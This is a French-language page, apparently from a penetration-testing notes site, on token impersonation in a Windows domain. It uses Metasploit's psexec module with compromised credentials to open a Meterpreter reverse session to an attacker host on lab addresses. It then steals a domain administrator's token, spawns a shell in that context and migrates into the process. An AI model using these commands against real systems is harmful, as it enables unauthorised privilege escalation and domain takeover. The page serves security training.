---
icon: key
---

# Usurpation de jeton

Pour cette partie, nous utilisons `Metasploit`.

{% code overflow="wrap" %}
```bash
msfconsole
```
{% endcode %}

Nous partons du principe que nous avons déjà compromis le compte `user1`.

{% code overflow="wrap" %}
```bash
use exploit/windows/smb/psexec

show options
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3319).png" alt=""><figcaption></figcaption></figure>

Nous configurons ensuite le module avec les bons paramètres.

{% code overflow="wrap" %}
```bash
set rhosts 172.16.0.10
set rport 445
set smbdomain WHOAMI
set smbuser user1
set smbpass Password1234
set lhost 172.16.0.2
set lport 4444

run
shell
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3320).png" alt=""><figcaption></figcaption></figure>

Depuis `Meterpreter`, nous listons les processus actifs sur la machine.

{% code overflow="wrap" %}
```bash
ps
```
{% endcode %}

Certains processus peuvent appartenir à un administrateur du domaine.

<figure><img src="../../.gitbook/assets/image (3321).png" alt=""><figcaption></figcaption></figure>

Nous pouvons alors voler le jeton du processus ciblé à partir de son PID.

{% code overflow="wrap" %}
```bash
steal_token 6984 
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3322).png" alt=""><figcaption></figcaption></figure>

Ce jeton correspond à la session d’ouverture du compte administrateur.

Si nous ouvrons maintenant une shell, elle s’exécute dans le contexte de cet utilisateur.

{% code overflow="wrap" %}
```bash
shell
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3323).png" alt=""><figcaption></figcaption></figure>

Autre possibilité : migrer notre charge dans ce processus pour hériter de son contexte.

Si besoin, nous pouvons d’abord revenir à notre contexte initial.

{% code overflow="wrap" %}
```bash
rev2self
```
{% endcode %}

Nous lançons ensuite la migration vers le PID ciblé.

{% code overflow="wrap" %}
```bash
migrate 6984
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3324).png" alt=""><figcaption></figcaption></figure>

La limite reste simple : si le processus meurt, la session migrée tombe aussi.

> 172.16.0.10 - Meterpreter session 1 closed. Reason: Died

<figure><img src="../../.gitbook/assets/image (3325).png" alt="" width="547"><figcaption></figcaption></figure>
